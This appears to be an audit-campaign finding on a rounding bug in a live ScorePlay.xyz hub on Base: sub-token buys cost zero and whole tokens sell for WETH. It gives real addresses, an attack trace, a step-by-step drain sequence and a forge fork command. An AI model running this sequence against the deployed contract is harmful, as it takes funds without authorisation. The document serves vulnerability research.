# ScorePlay.xyz — old Base V1 hub zero-cost buy / whole-token sell rounding extraction

**Verdict:** EXTRACTABLE, confidence HIGH (deterministic deployed-bytecode PoC on Base fork)
**Protocol:** ScorePlay.xyz (old Base V1 LBC hub family)
**Category / track:** Prediction Market / `prediction-launchpad`
**Primary chain (PoC):** Base (chain id 8453), pinned fork block `76546500`
**Campaign:** remaining-defi-categories wave 50, agent 20, queue rank 2488
**Dossier slug:** `scoreplay.xyz-old-v1-hub-rounding` (no EX number assigned)

## 1. Deployment and address summary

ScorePlay.xyz is primarily reachable today on three mainnet chains (Base, Sophon, Avalanche). Full discovery found several generations:

| Generation / role | Chain | Known address | Evidence |
|---|---|---|---|
| **Old V1 LBC hub (vulnerable, holds WETH)** | Base | **`0x8aCe76Ce99032d3F74a12b1258aa645D889fBD0D`** (`0x8ace...`) | Direct CREATE nonce 104 of ScorePlay deployer/taxWallet `0x2b9eBaedE84f9C3F56327905b2e9189721cEe11f`; runtime 21,888 bytes, code hash `0x7c1ce46481e9...`; holds `408,402,250,089,996` wei WETH; `getTotalLBCs() = 2` |
| Old V1 LBC hub (earlier, smaller WETH balance) | Base | `0xad8367b7c6a6dcebf1a39713e21e6b66325317b4` | Direct CREATE nonce 11 of `0x2b9e...`; 19,486 bytes, code hash `0xd739dcb7194e...`; WETH `1,100,000,000,000` wei; one LBC `TEST` `0xB891BB240723B86410238A908a2D0995E56656cc`; sell cannot cover revenue, no successful extraction found |
| V1 LBC hub (24 country tokens, zero custody) | Base | `0xFcab8B765FB0BCB05407d16173941e2d1F09DE12` | Direct CREATE nonce 123 of `0x2b9e...`; 23,143 bytes; 24 LBC tokens, WETH/ETH/USDC all 0 at pin |
| Old V1 hub child token `kasd2` (**withdrawable reserve**) | Base | **`0x73a373609e0E74cF01CbA0071e89dF86C3254f28`** | LBC index 1 of hub `0x8ace...`; `lbcs(kasd2).ethBalance = 124,000,000,000,000` wei; `liquidityDeployed=false`, `eliminated=false`, `paused=false` |
| Old V1 hub child token `kasd` | Base | `0x00af3E2aEABc0F8a886862D017EB4754865B20E0` | LBC index 0 of hub `0x8ace...`; `liquidityDeployed=true`; Uniswap V2 pair `0xA9686D658a565DC15ae00072b853d80244CE7f84` with ~8.294e12 wei WETH; buying/selling blocked |
| Current fixed EnhancedSportsPrediction (source-verified exact) | Base | `0x5985c69552df64917b1b43eeeb0270a0615122b9` | Sourcify exact match, Solidity 0.8.22 viaIR; `owner/oracle = 0xaaB676...`; USDC balance `357,970,497` raw; `totalFeesCollected = 334,451,500`; `totalBettingVolume = 39,395,757,899`; no unprivileged extraction found |
| Legacy EnhancedSportsPrediction | Base | `0x98504d695a6616c2379e9e1642c11ec017061ef0` | CREATE nonce 0 of `0xaaB6...`; 6,244 bytes; `houseFee=1`; 0 USDC, 0 volume |
| EnhancedSportsPrediction fixed | Sophon | `0x0f646ad0b32e2adacfa702d02e37ae26737d82d` | 28,320-byte EraVM runtime; owner/oracle `0xaaB6...`; USDC balance `29,667,763` raw; `totalBettingVolume = 107,872,506,023`; fixed behavior confirmed on fork probes |
| EnhancedSportsPrediction legacy (fee double-count) | Sophon | `0xfed5a2912b6ce59425d50975e4622c33bdd6d5b8` | 29,280-byte EraVM runtime; owner/oracle `0x6E1a...`; USDC balance `79,700`; `totalFeesCollected = 159,400` (> balance, withdrawFees reverts); privileged-only accounting bugs, no unprivileged extraction found |
| EnhancedSportsPrediction fixed (same source as Base) | Avalanche | `0x68ed1c04e354d1eaa61fe8569fc09af293fc070e` | Sourcify exact match Solidity 0.8.28 viaIR; owner/oracle `0xaaB6...`; USDC balance `100,000` raw; `totalBettingVolume = 612,400,000`; no unprivileged extraction |
| EnhancedSportsPrediction fixed | Avalanche | `0xe10f61a69088bacf1d6d16cf2f9d0ae4ff5eebbe` | Direct CREATE nonce 5 of `0x6E1a...`; same runtime hash `0x59c44ffaf9...`; owner `0x6E1a...`, oracle `0xaaB6...`; 0 balances/volume |
| LBC hub child tokens | Base | 24 tokens under `0xFcab...`, plus `kasd`, `kasd2`, `TEST` | `getLBCs()` on each hub; all scanned for balances |

### Lineage sweep (full pass)

- **Deployer `0x2b9eBaedE84f9C3F56327905b2e9189721cEe11f`** (ScorePlay old deployer / taxWallet) on Base: nonce 434; 38 direct CREATE contracts with live runtime code (37 distinct runtime code clusters). This is the historical LBC-hub family: 0x8ace (nonce 104), 0xad83 (nonce 11), 0xfcab (nonce 123), old hub iterations, token templates and helper libraries (e.g. pricing library `0x88962780...` used by 0x8ace, `0xf5e6aaf3...` used by 0xfcab). Only 0x8ace and 0xad83 hold WETH; all others were scanned for ETH/WETH/USDC/token balances and hold no protocol value at pin.
- **Deployer `0xaaB676BAa80A2c298Db3dDb2D4624D44f2CD26bE`** (current ScorePlay owner/oracle) on Base: nonce 1,613, exactly two live direct CREATE contracts: `0x9850...` (nonce 0) and `0x5985...` (nonce 1). On Sophon nonce 2,876 (owner of `0x0f646...`; deployer inferred from `Ownable(msg.sender)` and same owner/oracle); on Avalanche nonce 156 with no direct CREATE code hits (it is oracle on the two 0x6E1a-deployed prediction contracts).
- **Deployer `0x6E1aa973cAd110D9F9187c74E8F0860fB01244FC`** on Avalanche: nonce 129, 31 direct CREATE contracts with code. Only two are ScorePlay prediction contracts: nonce 5 `0xe10f...` and nonce 6 `0x68ed...` (both 6,239 bytes, runtime hash `0x59c44ffaf9...`). The other 29 are non-ScorePlay clusters (ERC-4626/LayerZero-OFT-style contracts ~20–21 KB, ERC-20 token contracts ~2.2 KB, small proxies/implementations ~0.8–0.9 KB); all have zero USDC/USDC.e/AVAX balances. On Sophon nonce 46: deployer of `0xfed5...` (owner/oracle `0x6E1a...`).
- **Base old hub `0x8ace` child creations:** `0x00af...` (`kasd`) and `0x73a3...` (`kasd2`). Old hub `0xad83` child: `0xB891...` (`TEST`). Old hub `0xfcab` child family: 24 `$EUR24*` tokens.
- **Runtime code clusters (key):** Base fixed prediction `0x5985` = 6,480 bytes; Avalanche fixed `0x68ed`/`0xe10f` = 6,239 bytes same hash; Base legacy `0x9850` = 6,244 bytes; Base old V1 hub `0x8ace` = 21,888 bytes (`0x7c1ce46481e9...`); Base old hub `0xad83`/`0x19c9...` = 19,486 bytes (`0xd739dcb7194e...`); Base V1 hub `0xfcab` = 23,143 bytes (`0x72d3db30ccf2...`); Base old tokens 5,550 bytes; Base `TEST` token 3,568 bytes; Sophon EraVM bytecode hashes differ by chain/code generation (0x0f646 28,320 bytes; 0xfed5 29,280 bytes).
- **Chains checked with no ScorePlay code found:** Ethereum (nonces 3/2 for 0xaaB6/0x6E1a, 0 for 0x2b9e), Polygon/Arbitrum/Optimism (0/3/0 nonces), Avalanche Fuji testnet (0xaaB6 nonce 1; testnet only, no real-value TVL). DefiLlama adapter claims Base + Sophon; archived 2026 docs additionally list Avalanche mainnet/Fuji.

## 2. Bug

The vulnerable contract is the historical Base V1 LBC hub `0x8aCe76Ce99032d3F74a12b1258aa645D889fBD0D` (`0x8ace...`), still live with WETH custody and two LBC tokens. Its pricing delegate library (`0x88962780c28F04ac9442A4C33910C99afAfBFec1`, selectors `0x033bab25` buy quote and `0x76e2a4b3` sell quote) truncates the token amount by `1e18` inside the price formula.

Observed on-chain trace of `buyTokens(kasd2, lots)` (Base fork block `76546500`):

```
buyTokens(kasd2, 999999999999999999)  [lots < 1e18]
  kasd2.totalSupply() -> 41e18
  delegate 0x88962780...::calculatePurchaseCost(61e18, 999999999999999999) -> 0
  WETH.deposit{value: 0}()
  kasd2.mint(attacker, 999999999999999999)
  WETH.transfer(taxWallet, 0)
  => attacker receives 999,999,999,999,999,999 kasd2 for 0 ETH
```

`buyTokens` computes `cost = calculatePurchaseCost(lbc.tokensBoughtBack + totalSupply, lots)`. Because the library divides `lots` by `1e18` (whole-token units) in its polynomial, any `lots < 1e18` returns `cost = 0`. `msg.value = 0` satisfies `msg.value >= cost + fee`, `WETH.deposit()` with 0 succeeds, and the hub mints `lots` tokens to the caller for free. `totalSupply` increases, but the below-1e18 fractional amount is lost in the pricing floor.

Then `sellTokens(kasd2, 1e18)` uses the sell formula (`0x76e2a4b3`) in whole `1e18` units, which returns a non-zero positive ETH amount. It burns `1e18` tokens from the caller via the hub's owner/minter privilege, subtracts the gross revenue from `lbcs[kasd2].ethBalance`, sends 2.5% WETH fee to `taxWallet`, unwraps WETH and sends the net native ETH to the caller.

The attacker can repeat `buyTokens(kasd2, 0.5e18)` twice (total cost 0 ETH, 1e18 tokens minted) and sell `1e18` tokens in each cycle. `lbcs[kasd2].ethBalance` bounds total gross extraction to `124,000,000,000,000` wei, of which the attacker captures the post-2.5%-fee net `118,511,250,000,000` wei native ETH.

### Attack sequence (all unprivileged, no approvals/keys/capital)
1. At Base block `76546500`, attacker `0xBEEF` starts with 0 ETH/0 tokens.
2. Call `hub.buyTokens(0x73a3..., 500000000000000000)` with `msg.value = 0` twice. Each call costs 0 ETH and mints `5e17` kasd2 tokens; attacker now holds `1e18` kasd2.
3. Call `hub.sellTokens(0x73a3..., 1000000000000000000)`. Hub burns `1e18` kasd2 from the caller, credits gross ~`7,150,000,000,000` wei, pays 2.5% (`178,750,000,000` wei) WETH to `taxWallet`, unwraps the rest and sends `6,971,250,000,000` wei (~0.00000697 ETH) native ETH to attacker. `lbcs[kasd2].ethBalance` drops by `7,150,000,000,000`.
4. Repeat steps 2–3. The cycle succeeds 17 times; on the 18th sell the computed revenue exceeds the remaining `2,450,000,000,000` wei and the hub reverts on subtraction/insufficient WETH. The attacker has received `118,511,250,000,000` wei native ETH in total.
5. End state: hub WETH balance falls from `408,402,250,089,996` to `286,852,250,089,996` wei; `lbcs[kasd2].ethBalance` falls from `124,000,000,000,000` to `2,450,000,000,000` wei; attacker net = `+118,511,250,000,000` wei; taxWallet earned `3,038,750,000,000` wei WETH as protocol fee.

## 3. Before/after state (Base fork block 76546500)

Pinned block hash: `0x80b5ff6cff84c774d4f2f5a05bcfc0fbdf35e4d8bddfba33ecd75ee329e1952e`; timestamp `1798499675` (2026-12-28T23:14:35Z).

| State | Before | After exploit (17 cycles) |
|---|---:|---:|
| Attacker initial ETH / WETH / kasd2 | 0 / 0 / 0 | — |
| Hub `0x8ace` WETH balance | `408,402,250,089,996` wei | `286,852,250,089,996` wei |
| Hub `0x8ace` native ETH balance | `0` | `0` |
| `lbcs(kasd2).ethBalance` | `124,000,000,000,000` wei | `2,450,000,000,000` wei |
| `taxWallet` (`0x2b9e...`) WETH delta | — | `+3,038,750,000,000` wei |
| Attacker native ETH delta | — | **`+118,511,250,000,000` wei** |
| Attacker WETH delta | — | `0` |
| Attacker kasd2 balance after last cycle | 0 | `0` (sold 1e18 each cycle) |
| `ruggedEthBalances(kasd)` | `284,402,250,089,996` wei | unchanged (role-gated path, not attacker-reachable) |

## 4. Economics

- ETH reference price at evidence timestamp: `$1,560.1426628` (DefiLlama coins API `coingecko:ethereum` at `1798499712`).
- **Net attacker gain:** `118,511,250,000,000` wei = `0.00011851125` ETH ≈ **$0.1849 USD** at the reference price.
- **Gross fees paid to protocol taxWallet:** `3,038,750,000,000` wei WETH ≈ `$0.0047` (already excluded from attacker net).
- Cost: Base gas for 34 zero-value `buyTokens` calls + 17 `sellTokens` calls; no initial capital. On Base L2 at typical gas prices the gas cost may approach or exceed the $0.18 gross value, so the finding is small in absolute dollars at current balances. It is a real deterministic unprivileged extraction of all economically withdrawable WETH from the hub's only sellable LBC.
- The remaining hub WETH (`286,852,250,089,996` wei) consists of `ruggedEthBalances(kasd)` (`284,402,250,089,996` wei) plus the sub-whole-token remainder (`2,450,000,000,000` wei); role-gated functions (`buyLBCWithRuggedEth`, `rugLiquidity`, `collectFeesFromLbc`, `deployLiquidity`, `emergencyRecover`, `setAddLbcs`, `toggleLeagueTeamPause`, etc.) revert with `cant call`/`AccessControlUnauthorizedAccount` for an unprivileged caller. The `kasd` token also cannot be minted or sold because `liquidityDeployed=true` (`cant buy` / `Cant sell`). So the extraction ceiling on this hub is the 124e12 wei `kasd2` accounting bucket.
- The earlier hub `0xad83` has `1,100,000,000,000` wei WETH and one `TEST` LBC; its zero-cost fractional buys also work, but selling `1e18` TEST reverts `Insufficient contract balance of WETH` because computed revenue exceeds the funded WETH/ethBalance, and amounts below `1e18` yield zero revenue; no extraction found there.

## 5. PoC and reproduction

- Test file: `research/campaigns/remaining-defi-categories/waves/wave_50/work/scoreplay.xyz/base_harness/test/ScorePlayExploit.t.sol`
- Test name: `test_exploit_old_v1_hub_zero_cost_buy_rounding`
- Pinned fork block: Base `76546500`
- Evidence log (captured output is small and saved at `research/campaigns/remaining-defi-categories/waves/wave_50/work/scoreplay.xyz/evidence/scoreplay-exploit.log`)
- Reproduce:
  ```bash
  cd research/campaigns/remaining-defi-categories/waves/wave_50/work/scoreplay.xyz/base_harness
  /tmp/fz/forge test --root . \
    --fork-url https://base-rpc.publicnode.com \
    --fork-block-number 76546500 \
    --match-test test_exploit_old_v1_hub_zero_cost_buy_rounding -vv
  ```
- Observed output (PASS):
  ```
  pin_block: 76546500
  hub_weth_before: 408402250089996
  lbc_ethBalance_before: 124000000000000
  cycles: 17
  lbc_ethBalance_after: 2450000000000
  hub_weth_after: 286852250089996
  attacker_eth_net_wei: 118511250000000
  [PASS] test_exploit_old_v1_hub_zero_cost_buy_rounding()
  ```

## 6. Risks and caveats

- This is an old/test-token generation of the ScorePlay LBC hub (`kasd`/`kasd2` names, tiny test liquidity); the current fixed `EnhancedSportsPrediction` contracts on Base (`0x5985...`), Sophon (`0x0f646...`) and Avalanche (`0x68ed...`) do not contain the LBC hub code and were separately checked with fork probes/fuzz; no equivalent extraction path was found there.
- The dollar value is small (`~$0.18`) and gas on Base could consume the gain depending on L1/L2 gas price; the bug is still unprivileged, live, and deterministic against current deployed bytecode.
- Previous hub `0xfcab` has no WETH/USDC/ETH backing and no extractable balance; tradeable `kasd` pair WETH (`~8.29e12` wei) cannot be attacked because `buyTokens(kasd)` and `sellTokens(kasd)` are both blocked (`liquidityDeployed=true`).
- The exploit depends on `calculatePurchaseCost`/sell-quote delegate library `0x88962780...` remaining at that address and on `lbcs[kasd2]` not being paused/eliminated/liquidity-deployed or rugged by its admin; falsifier: if `0x73a3...` becomes paused/eliminated or its `ethBalance` is zeroed/rugged, or if Base hub `0x8ace`'s WETH balance falls below a `1e18`-token sell payout, the extractable amount changes/disappears.
